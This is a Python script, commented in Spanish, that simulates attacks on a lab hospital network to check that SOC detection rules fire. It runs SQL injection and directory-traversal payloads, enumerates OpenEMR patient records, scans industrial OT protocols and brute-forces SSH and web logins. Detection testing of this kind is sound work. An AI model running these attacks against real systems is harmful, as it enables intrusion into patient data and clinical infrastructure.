#!/usr/bin/env python3
"""
================================================================================
HOSPITAL SOC ATTACK SIMULATOR
================================================================================
Autor: Carlos G. Ramírez Zumbado
Fecha: Febrero 2026
Propósito: Validar reglas de detección del SOC hospitalario

ADVERTENCIA: Este script es solo para uso en entornos de laboratorio.
             No ejecutar en sistemas de producción.

Reglas objetivo:
- 100010: Detección de escaneo Nmap (Snort)
- 100100: Kill chain - Reconocimiento + bloqueo
- 100110: Acceso a datos de pacientes (OpenEMR)
- 100111: Enumeración masiva de pacientes
- 100310: SQL Injection en OpenEMR
- 100500: Movimiento lateral IT->OT
- 100701: Tráfico bloqueado por firewall
================================================================================
"""

import subprocess
import requests
import time
import sys
import argparse
import socket
from datetime import datetime
from urllib.parse import quote

# Colores para output
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    PURPLE = '\033[95m'
    CYAN = '\033[96m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

def print_banner():
    banner = f"""
{Colors.RED}
    ╔═══════════════════════════════════════════════════════════════════╗
    ║                                                                   ║
    ║   ██╗  ██╗ ██████╗ ███████╗██████╗ ██╗████████╗ █████╗ ██╗        ║
    ║   ██║  ██║██╔═══██╗██╔════╝██╔══██╗██║╚══██╔══╝██╔══██╗██║        ║
    ║   ███████║██║   ██║███████╗██████╔╝██║   ██║   ███████║██║        ║
    ║   ██╔══██║██║   ██║╚════██║██╔═══╝ ██║   ██║   ██╔══██║██║        ║
    ║   ██║  ██║╚██████╔╝███████║██║     ██║   ██║   ██║  ██║███████╗   ║
    ║   ╚═╝  ╚═╝ ╚═════╝ ╚══════╝╚═╝     ╚═╝   ╚═╝   ╚═╝  ╚═╝╚══════╝   ║
    ║                                                                   ║
    ║              SOC ATTACK SIMULATOR - LAB ONLY                      ║
    ║                                                                   ║
    ╚═══════════════════════════════════════════════════════════════════╝
{Colors.RESET}
    """
    print(banner)

def print_section(title):
    print(f"\n{Colors.CYAN}{'='*70}")
    print(f" {title}")
    print(f"{'='*70}{Colors.RESET}\n")

def print_attack(name, rule_id, mitre_id=""):
    mitre_str = f" | MITRE: {mitre_id}" if mitre_id else ""
    print(f"{Colors.YELLOW}[ATTACK]{Colors.RESET} {name}")
    print(f"{Colors.PURPLE}[TARGET]{Colors.RESET} Regla {rule_id}{mitre_str}")

def print_success(msg):
    print(f"{Colors.GREEN}[✓]{Colors.RESET} {msg}")

def print_error(msg):
    print(f"{Colors.RED}[✗]{Colors.RESET} {msg}")

def print_info(msg):
    print(f"{Colors.BLUE}[i]{Colors.RESET} {msg}")

def check_tool(tool):
    """Verifica si una herramienta está instalada"""
    try:
        subprocess.run([tool, "--version"], capture_output=True, timeout=5)
        return True
    except:
        return False

def check_connectivity(host, port):
    """Verifica conectividad a un host:puerto"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(3)
        result = sock.connect_ex((host, port))
        sock.close()
        return result == 0
    except:
        return False

# ==============================================================================
# ESCENARIO 1: RECONOCIMIENTO PERIMETRAL
# Reglas: 100010, 100701, 100100
# ==============================================================================

def attack_nmap_scan(target, ports="22,80,443,8080,3306"):
    """
    Ejecuta escaneo Nmap para activar:
    - Regla 100010: Detección Snort
    - Regla 100701: Bloqueo pfSense
    - Regla 100100: Kill chain (correlación)
    """
    print_section("ESCENARIO 1: RECONOCIMIENTO PERIMETRAL")
    print_attack("Escaneo Nmap SYN", "100010, 100701, 100100", "T1046")
    
    if not check_tool("nmap"):
        print_error("Nmap no está instalado. Instalar con: apt install nmap")
        return False
    
    print_info(f"Objetivo: {target}")
    print_info(f"Puertos: {ports}")
    print_info("Ejecutando escaneo...")
    
    try:
        # Escaneo SYN (requiere root)
        cmd = ["nmap", "-sS", "-p", ports, "-T4", "--max-retries", "1", target]
        print_info(f"Comando: {' '.join(cmd)}")
        
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
        
        if result.returncode == 0:
            print_success("Escaneo completado")
            print_info("Snort debería detectar: ET SCAN / Nmap patterns")
            
            # Mostrar puertos abiertos encontrados
            for line in result.stdout.split('\n'):
                if '/tcp' in line and 'open' in line:
                    print_info(f"  Puerto abierto: {line.strip()}")
        else:
            print_error(f"Error en escaneo: {result.stderr}")
            
    except subprocess.TimeoutExpired:
        print_error("Timeout en escaneo")
    except PermissionError:
        print_error("Se requieren permisos de root para escaneo SYN")
        print_info("Ejecutar con: sudo python3 hospital_attack_simulator.py")
    
    return True

def attack_aggressive_scan(target):
    """
    Escaneo agresivo con scripts Nmap
    """
    print_attack("Escaneo agresivo con NSE scripts", "100010", "T1046")
    
    if not check_tool("nmap"):
        print_error("Nmap no está instalado")
        return False
    
    print_info(f"Objetivo: {target}")
    print_info("Ejecutando escaneo con scripts...")
    
    try:
        cmd = ["nmap", "-sV", "--script=http-headers,http-title", "-p", "80,8080,8081", target]
        print_info(f"Comando: {' '.join(cmd)}")
        
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=180)
        
        if result.returncode == 0:
            print_success("Escaneo con scripts completado")
            print_info("Snort debería detectar: Nmap Scripting Engine")
        
    except subprocess.TimeoutExpired:
        print_error("Timeout en escaneo")
    
    return True

# ==============================================================================
# ESCENARIO 2: ABUSO DE SERVICIO CLÍNICO (OpenEMR)
# Reglas: 100110, 100111, 100310
# ==============================================================================

def attack_patient_enumeration(target, port=8081, count=10):
    """
    Enumeración masiva de pacientes para activar:
    - Regla 100110: Acceso a datos de pacientes
    - Regla 100111: Enumeración masiva (8+ accesos en 120s)
    """
    print_section("ESCENARIO 2: ABUSO DE SERVICIO CLÍNICO")
    print_attack(f"Enumeración de {count} pacientes", "100110, 100111", "T1005")
    
    base_url = f"http://{target}:{port}"
    
    # Verificar conectividad
    if not check_connectivity(target, port):
        print_error(f"No se puede conectar a {target}:{port}")
        print_info("Verificar que OpenEMR está corriendo")
        return False
    
    print_info(f"URL base: {base_url}")
    print_info(f"Accediendo a {count} registros de pacientes...")
    
    # Endpoints comunes de OpenEMR para acceso a pacientes
    endpoints = [
        "/interface/patient_file/summary/demographics.php?pid={}",
        "/interface/patient_file/summary/summary_bottom.php?pid={}",
        "/interface/patient_file/history/history.php?pid={}",
        "/interface/patient_file/encounter/encounter_top.php?pid={}",
    ]
    
    successful = 0
    for i in range(1, count + 1):
        pid = 1000 + i
        endpoint = endpoints[i % len(endpoints)].format(pid)
        url = base_url + endpoint
        
        try:
            response = requests.get(url, timeout=5, allow_redirects=False)
            status = response.status_code
            
            if status in [200, 302]:
                print_info(f"  [{i}/{count}] PID {pid} - Status: {status}")
                successful += 1
            else:
                print_info(f"  [{i}/{count}] PID {pid} - Status: {status} (puede requerir auth)")
                
        except requests.exceptions.RequestException as e:
            print_error(f"  [{i}/{count}] Error: {str(e)[:50]}")
        
        # Pequeña pausa para no saturar
        time.sleep(0.5)
    
    print_success(f"Enumeración completada: {successful}/{count} exitosos")
    print_info("Si se hicieron 8+ accesos, regla 100111 debería activarse")
    
    return True

def attack_sql_injection(target, port=8081):
    """
    Inyección SQL para activar:
    - Regla 100310: SQLi detectado en activo clínico
    """
    print_attack("SQL Injection en OpenEMR", "100310", "T1190")
    
    base_url = f"http://{target}:{port}"
    
    if not check_connectivity(target, port):
        print_error(f"No se puede conectar a {target}:{port}")
        return False
    
    print_info(f"URL base: {base_url}")
    print_info("Enviando payloads de SQL Injection...")
    
    # Payloads de SQLi comunes
    sqli_payloads = [
        ("OR 1=1", "' OR '1'='1"),
        ("OR 1=1 --", "' OR '1'='1' --"),
        ("UNION SELECT", "' UNION SELECT NULL,NULL,NULL--"),
        ("UNION SELECT (2)", "1' UNION SELECT username,password FROM users--"),
        ("Sleep-based", "1' AND SLEEP(3)--"),
        ("Error-based", "1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--"),
    ]
    
    # Endpoints vulnerables comunes
    endpoints = [
        "/interface/main/finder/patient_finder.php?patient={}",
        "/interface/patient_file/summary/demographics.php?pid={}",
        "/interface/login/login.php?user={}",
        "/index.php?id={}",
    ]
    
    for payload_name, payload in sqli_payloads:
        encoded_payload = quote(payload)
        
        for endpoint in endpoints:
            url = base_url + endpoint.format(encoded_payload)
            
            try:
                print_info(f"  Probando: {payload_name}")
                response = requests.get(url, timeout=10, allow_redirects=False)
                
                # Buscar indicadores de SQLi exitoso o error de SQL
                if any(x in response.text.lower() for x in ['sql', 'mysql', 'syntax', 'query']):
                    print_success(f"  Posible SQLi detectado con: {payload_name}")
                
            except requests.exceptions.RequestException:
                pass
            
            time.sleep(0.3)
    
    print_success("Payloads de SQLi enviados")
    print_info("Wazuh debería detectar estos patrones vía regla 31103 -> 100310")
    
    return True

def attack_directory_traversal(target, port=8081):
    """
    Intento de directory traversal
    """
    print_attack("Directory Traversal", "100310", "T1190")
    
    base_url = f"http://{target}:{port}"
    
    traversal_payloads = [
        "../../../etc/passwd",
        "....//....//....//etc/passwd",
        "..%2f..%2f..%2fetc/passwd",
        "/etc/passwd%00",
    ]
    
    endpoints = [
        "/interface/main/tabs/main.php?page={}",
        "/index.php?file={}",
    ]
    
    print_info("Enviando payloads de directory traversal...")
    
    for payload in traversal_payloads:
        for endpoint in endpoints:
            url = base_url + endpoint.format(quote(payload))
            try:
                response = requests.get(url, timeout=5)
                if "root:" in response.text:
                    print_success(f"Traversal exitoso: {payload[:30]}")
            except:
                pass
    
    print_success("Payloads de traversal enviados")
    return True

# ==============================================================================
# ESCENARIO 3: MOVIMIENTO LATERAL IT -> OT
# Reglas: 100500, 100701
# ==============================================================================

def attack_lateral_movement(ot_targets=None):
    """
    Intento de acceso a red OT para activar:
    - Regla 100500: Intento de salto de red IT->OT
    - Regla 100701: Tráfico bloqueado
    """
    print_section("ESCENARIO 3: MOVIMIENTO LATERAL IT -> OT")
    print_attack("Intento de acceso a red OT", "100500, 100701", "T1021, T1071")
    
    if ot_targets is None:
        # IPs típicas de red OT en el laboratorio
        ot_targets = [
            ("192.168.30.10", 22, "SSH"),
            ("192.168.30.10", 23, "Telnet"),
            ("192.168.30.10", 502, "Modbus"),
            ("192.168.30.50", 22, "SSH"),
            ("192.168.30.50", 80, "HTTP"),
            ("192.168.30.100", 102, "S7comm"),
            ("192.168.30.100", 44818, "EtherNet/IP"),
        ]
    
    print_info("Intentando conexiones a red OT (192.168.30.0/24)...")
    print_info("Estos intentos deberían ser bloqueados por pfSense")
    
    for ip, port, service in ot_targets:
        print_info(f"  Intentando {service} -> {ip}:{port}")
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            result = sock.connect_ex((ip, port))
            sock.close()
            
            if result == 0:
                print_success(f"  Conexión exitosa (¡segmentación falla!)")
            else:
                print_info(f"  Bloqueado/cerrado (esperado)")
                
        except socket.timeout:
            print_info(f"  Timeout (probablemente bloqueado)")
        except Exception as e:
            print_info(f"  Error: {str(e)[:30]}")
        
        time.sleep(0.5)
    
    print_success("Intentos de movimiento lateral completados")
    print_info("pfSense debería haber bloqueado y generado logs")
    
    return True

def attack_protocol_scan_ot(target_network="192.168.30"):
    """
    Escaneo de protocolos industriales en red OT
    """
    print_attack("Escaneo de protocolos industriales", "100500", "T1046")
    
    # Puertos de protocolos industriales comunes
    industrial_ports = {
        102: "S7comm (Siemens)",
        502: "Modbus TCP",
        2222: "EtherNet/IP",
        4840: "OPC UA",
        20000: "DNP3",
        44818: "EtherNet/IP",
        47808: "BACnet",
    }
    
    print_info("Escaneando puertos industriales en red OT...")
    
    for host_suffix in [10, 20, 30, 50, 100]:
        target = f"{target_network}.{host_suffix}"
        
        for port, protocol in industrial_ports.items():
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                result = sock.connect_ex((target, port))
                sock.close()
                
                if result == 0:
                    print_success(f"  {target}:{port} ({protocol}) - ABIERTO")
                    
            except:
                pass
    
    print_success("Escaneo de protocolos industriales completado")
    return True

# ==============================================================================
# ESCENARIO 4: ATAQUES DE FUERZA BRUTA
# Reglas: 10110 (Entra ID fallido)
# ==============================================================================

def attack_ssh_bruteforce(target, port=22, attempts=5):
    """
    Simula intentos de fuerza bruta SSH
    """
    print_section("ESCENARIO 4: ATAQUES DE AUTENTICACIÓN")
    print_attack(f"Fuerza bruta SSH ({attempts} intentos)", "Auth failure rules", "T1110")
    
    if not check_connectivity(target, port):
        print_error(f"Puerto SSH no accesible en {target}:{port}")
        return False
    
    print_info(f"Objetivo: {target}:{port}")
    print_info(f"Intentando {attempts} logins fallidos...")
    
    users = ["admin", "root", "administrator", "openemr", "hospital"]
    passwords = ["password", "123456", "admin", "test", "hospital123"]
    
    if check_tool("sshpass"):
        for i in range(attempts):
            user = users[i % len(users)]
            passwd = passwords[i % len(passwords)]
            
            print_info(f"  [{i+1}/{attempts}] Probando {user}:{passwd}")
            
            try:
                cmd = ["sshpass", "-p", passwd, "ssh", "-o", "StrictHostKeyChecking=no",
                       "-o", "ConnectTimeout=3", f"{user}@{target}", "exit"]
                subprocess.run(cmd, capture_output=True, timeout=5)
            except:
                pass
            
            time.sleep(0.5)
    else:
        print_info("sshpass no disponible, usando conexiones directas...")
        for i in range(attempts):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                sock.connect((target, port))
                sock.send(b"SSH-2.0-OpenSSH_8.0\r\n")
                sock.recv(1024)
                sock.close()
                print_info(f"  [{i+1}/{attempts}] Conexión SSH realizada")
            except:
                pass
            time.sleep(0.3)
    
    print_success("Intentos de fuerza bruta completados")
    return True

def attack_web_bruteforce(target, port=8081, attempts=5):
    """
    Simula fuerza bruta en login web de OpenEMR
    """
    print_attack(f"Fuerza bruta web login ({attempts} intentos)", "31103, 100310", "T1110")
    
    login_url = f"http://{target}:{port}/interface/login/login.php"
    
    if not check_connectivity(target, port):
        print_error(f"No se puede conectar a {target}:{port}")
        return False
    
    print_info(f"URL de login: {login_url}")
    
    credentials = [
        ("admin", "wrongpass1"),
        ("admin", "wrongpass2"),
        ("admin", "' OR '1'='1"),
        ("administrator", "password"),
        ("root", "admin123"),
    ]
    
    session = requests.Session()
    
    for i, (user, passwd) in enumerate(credentials[:attempts]):
        print_info(f"  [{i+1}/{attempts}] Probando {user}:{passwd[:15]}...")
        
        try:
            data = {
                "authUser": user,
                "clearPass": passwd,
                "languageChoice": "1",
            }
            
            response = session.post(login_url, data=data, timeout=5, allow_redirects=False)
            
            if "invalid" in response.text.lower() or response.status_code == 200:
                print_info(f"    Login fallido (esperado)")
            
        except requests.exceptions.RequestException as e:
            print_error(f"    Error: {str(e)[:40]}")
        
        time.sleep(0.5)
    
    print_success("Intentos de fuerza bruta web completados")
    return True

# ==============================================================================
# EJECUCIÓN PRINCIPAL
# ==============================================================================

def run_all_attacks(config):
    """Ejecuta todos los escenarios de ataque"""
    
    print_banner()
    
    print(f"\n{Colors.BOLD}Configuración:{Colors.RESET}")
    print(f"  Gateway/Firewall: {config['gateway']}")
    print(f"  OpenEMR:          {config['openemr']}:{config['openemr_port']}")
    print(f"  Red OT:           {config['ot_network']}.0/24")
    
    print(f"\n{Colors.YELLOW}Presiona Enter para comenzar o Ctrl+C para cancelar...{Colors.RESET}")
    input()
    
    start_time = datetime.now()
    results = {}
    
    # Escenario 1: Reconocimiento
    try:
        results['nmap_scan'] = attack_nmap_scan(config['gateway'])
        time.sleep(2)
        results['aggressive_scan'] = attack_aggressive_scan(config['gateway'])
        time.sleep(2)
    except KeyboardInterrupt:
        print_info("Escenario 1 cancelado")
    
    # Escenario 2: Abuso de servicio clínico
    try:
        results['patient_enum'] = attack_patient_enumeration(
            config['openemr'], 
            config['openemr_port'],
            count=10
        )
        time.sleep(2)
        results['sqli'] = attack_sql_injection(config['openemr'], config['openemr_port'])
        time.sleep(2)
        results['traversal'] = attack_directory_traversal(config['openemr'], config['openemr_port'])
        time.sleep(2)
    except KeyboardInterrupt:
        print_info("Escenario 2 cancelado")
    
    # Escenario 3: Movimiento lateral
    try:
        results['lateral'] = attack_lateral_movement()
        time.sleep(2)
        results['industrial_scan'] = attack_protocol_scan_ot(config['ot_network'])
        time.sleep(2)
    except KeyboardInterrupt:
        print_info("Escenario 3 cancelado")
    
    # Escenario 4: Fuerza bruta
    try:
        results['ssh_brute'] = attack_ssh_bruteforce(config['openemr'])
        time.sleep(2)
        results['web_brute'] = attack_web_bruteforce(config['openemr'], config['openemr_port'])
    except KeyboardInterrupt:
        print_info("Escenario 4 cancelado")
    
    # Resumen
    end_time = datetime.now()
    duration = (end_time - start_time).seconds
    
    print_section("RESUMEN DE EJECUCIÓN")
    
    print(f"Duración total: {duration} segundos\n")
    print("Ataques ejecutados:")
    
    for attack, success in results.items():
        status = f"{Colors.GREEN}✓{Colors.RESET}" if success else f"{Colors.RED}✗{Colors.RESET}"
        print(f"  [{status}] {attack}")
    
    print(f"\n{Colors.CYAN}Reglas que deberían haberse activado:{Colors.RESET}")
    print("  - 100010: Detección de escaneo Nmap")
    print("  - 100100: Kill chain (correlación)")
    print("  - 100110: Acceso a datos de pacientes")
    print("  - 100111: Enumeración masiva")
    print("  - 100310: SQL Injection")
    print("  - 100500: Movimiento lateral IT->OT")
    print("  -  ")
    
    print(f"\n{Colors.YELLOW}Verificar alertas en Wazuh:{Colors.RESET}")
    print("  grep '100010\\|100100\\|100110\\|100111\\|100310\\|100500\\|100701' /var/ossec/logs/alerts/alerts.log")
    
    return results

def main():
    parser = argparse.ArgumentParser(
        description="Hospital SOC Attack Simulator - Lab Only",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Ejemplos:
  python3 hospital_attack_simulator.py --all
  python3 hospital_attack_simulator.py --scan-only
  python3 hospital_attack_simulator.py --sqli-only
  python3 hospital_attack_simulator.py --lateral-only
  
Configuración por defecto:
  Gateway:    192.168.10.1
  OpenEMR:    192.168.20.101:8081
  Red OT:     192.168.30.0/24
        """
    )
    
    parser.add_argument("--gateway", default="192.168.10.1",
                        help="IP del gateway/firewall (default: 192.168.10.1)")
    parser.add_argument("--openemr", default="192.168.20.101",
                        help="IP del servidor OpenEMR (default: 192.168.20.101)")
    parser.add_argument("--openemr-port", type=int, default=8081,
                        help="Puerto de OpenEMR (default: 8081)")
    parser.add_argument("--ot-network", default="192.168.30",
                        help="Red OT sin último octeto (default: 192.168.30)")
    
    parser.add_argument("--all", action="store_true",
                        help="Ejecutar todos los escenarios")
    parser.add_argument("--scan-only", action="store_true",
                        help="Solo escenario 1: Reconocimiento")
    parser.add_argument("--sqli-only", action="store_true",
                        help="Solo escenario 2: Abuso clínico")
    parser.add_argument("--lateral-only", action="store_true",
                        help="Solo escenario 3: Movimiento lateral")
    parser.add_argument("--brute-only", action="store_true",
                        help="Solo escenario 4: Fuerza bruta")
    
    args = parser.parse_args()
    
    config = {
        'gateway': args.gateway,
        'openemr': args.openemr,
        'openemr_port': args.openemr_port,
        'ot_network': args.ot_network,
    }
    
    print_banner()
    
    if args.scan_only:
        print_section("MODO: Solo reconocimiento")
        attack_nmap_scan(config['gateway'])
        attack_aggressive_scan(config['gateway'])
        
    elif args.sqli_only:
        print_section("MODO: Solo abuso clínico")
        attack_patient_enumeration(config['openemr'], config['openemr_port'])
        attack_sql_injection(config['openemr'], config['openemr_port'])
        
    elif args.lateral_only:
        print_section("MODO: Solo movimiento lateral")
        attack_lateral_movement()
        attack_protocol_scan_ot(config['ot_network'])
        
    elif args.brute_only:
        print_section("MODO: Solo fuerza bruta")
        attack_ssh_bruteforce(config['openemr'])
        attack_web_bruteforce(config['openemr'], config['openemr_port'])
        
    elif args.all:
        run_all_attacks(config)
        
    else:
        parser.print_help()
        print(f"\n{Colors.YELLOW}Usa --all para ejecutar todos los escenarios{Colors.RESET}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Colors.RED}[!] Cancelado por usuario{Colors.RESET}")
        sys.exit(1)
